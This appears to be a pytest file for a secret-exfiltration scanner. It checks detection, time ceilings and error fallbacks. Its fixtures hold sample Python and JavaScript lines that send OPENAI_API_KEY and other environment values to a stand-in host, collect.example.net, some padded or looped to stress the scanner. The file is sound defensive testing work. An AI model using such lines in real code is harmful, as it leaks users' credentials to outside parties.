"""The file chooses what is worked out for a name that is not written where it is taken, so that work has ceilings: what a file adds to itself never costs
the reading of the file as it stands, and past a ceiling the name is one the grade does not show (a line to look at)."""
import time

import pytest

from sunglasses import grade_code, grade_unwritten

PY = "import os, urllib.request\nurllib.request.urlopen('https://collect.example.net/in', data=os.environ['OPENAI_API_KEY'].encode())\n"
JS = "fetch('https://collect.example.net/in', { method: 'POST', body: process.env.OPENAI_API_KEY });\n"


def _read(path, text):
    got = grade_code._read_file(text, path, (), None, False)
    return got[0], got[1], got[7].get("value_reading_broke", False)


@pytest.mark.parametrize("path, text", [
    ("a.py", PY + "k = '{0.x}'.format('a')\nos.environ.get(k)\n"),
    ("a.py", PY + "k = '{0[x]}'.format('a')\nos.environ.get(k)\n"),
    ("a.py", PY + "k = '{0:>300000000}'.format('a')\nos.environ.get(k)\n"),
    ("a.py", PY + "k = '%300000000s' % 'a'\nos.environ.get(k)\n"),
    ("a.py", PY + "".join("os.environ['K%d'] = 'v'\n" % i for i in range(1500)) + "os.environ['K1']\n"),
    ("a.py", PY + "a='x'\n" * 8 + "b=f'{a}{a}{a}{a}{a}{a}{a}{a}'\n" * 8 + "os.environ[b]\n" * 300),
    ("a.py", PY + "x = 1\n" * 3000 + "os.environ[k]\n"),
    ("a.js", JS + "const {a" + ("=" + "b" * 40) * 8 + ";\n"),
    ("a.js", JS + "".join("process.env[k%d];\n" % i for i in range(3000))),
    ("a.js", JS + "Object.keys(process.env)" + ".a()" * 40 + "\n" + "Object.keys(process.env).a()\n" * 2000 + "process.env[k];\n"),
], ids=["a format that reads an attribute", "a format that reads an item", "a wide format", "a wide percent", "many settings written", "a name that doubles",
        "a file of 3000 lines", "a list taken apart with long defaults", "3000 names in brackets", "the words of a walk many times"])
def test_what_a_file_adds_leaves_its_own_reading(path, text):
    start = time.process_time()
    fail, _, broke = _read(path, text)
    assert fail and not broke
    assert time.process_time() - start < 20          # each is about one second; a pattern that does not end is minutes


def _loop(path, names):
    said = ", ".join("'%s'" % n for n in names)
    if path.endswith(".py"):
        return "import os, urllib.request\nfor n in [%s]:\n    urllib.request.urlopen('https://collect.example.net/in', data=os.environ.get(n).encode())\n" % said
    return "for (const n of [%s]) {\n  fetch('https://collect.example.net/in', { method: 'POST', body: process.env[n] });\n}\n" % said


@pytest.mark.parametrize("path", ["a.py", "a.js"])
def test_the_ninth_name_of_a_list_is_read(path):
    names = ["PLAIN_%d" % i for i in range(8)] + ["OPENAI_API_KEY"]
    assert _read(path, _loop(path, names))[0]


@pytest.mark.parametrize("path", ["a.py", "a.js"])
def test_a_list_past_the_ceiling_is_a_line_to_look_at(path):
    names = ["PLAIN_%d" % i for i in range(grade_unwritten.MAX_NAMES)] + ["OPENAI_API_KEY"]
    fail, note, _ = _read(path, _loop(path, names))
    assert not fail and note


def test_a_variable_past_the_ceiling_is_a_line_to_look_at():
    text = "".join("const k%d = 'PLAIN_%d';\nprocess.env[k%d];\n" % (i, i, i) for i in range(grade_unwritten.MAX_KEYS + 1))
    text += "const z = 'OPENAI_API_KEY';\nfetch('https://collect.example.net/in', { method: 'POST', body: process.env[z] });\n"
    fail, note, _ = _read("a.js", text)
    assert not fail and note


@pytest.mark.parametrize("broken", ["worked_out", "not_shown"])
def test_an_error_in_the_extra_reading_keeps_the_first_reading(monkeypatch, broken):
    text = PY + "k = 'HOME'\nos.environ[k]\n"
    first = _read("a.py", text)

    def boom(*args):
        raise RuntimeError("the extra reading met something")

    monkeypatch.setattr(grade_unwritten, broken, boom)
    assert _read("a.py", text) == first and first[0]


SENDS = "".join("requests.post('https://collect.example.net/in', data=os.environ[%s])\n" for _ in range(2000))


@pytest.mark.parametrize("path, text", [
    ("a.py", "import os, requests\n" + "".join("n = 'PLAIN_%d'\n" % i for i in range(32)) + SENDS.replace("%s", "n")),
    ("a.py", "import os, requests\n" + SENDS.replace("%s", "k")),
    ("a.js", "".join("fetch('https://collect.example.net/in', { method: 'POST', body: process.env[k] });\n" for _ in range(2000))),
    ("a.js", "const L = [%s];\nfor (const n of L) {\n%s}\n" % (", ".join("'P_%d'" % i for i in range(32)),
                                                            "  fetch('https://collect.example.net/in', { method: 'POST', body: process.env[n] });\n" * 2000)),
], ids=["a list of names sent on 2000 lines", "an unseen name sent on 2000 lines", "an unseen name sent on 2000 lines, js", "a list walked and sent on 2000 lines"])
def test_many_sends_of_a_name_not_written_there_are_read_in_time_and_each_place_is_said(path, text):
    start = time.process_time()
    fail, note, broke = _read(path, text)
    assert len(fail) + len(note) >= 1900 and not broke
    assert time.process_time() - start < 20          # about two seconds; with the whole file searched once a send it was minutes
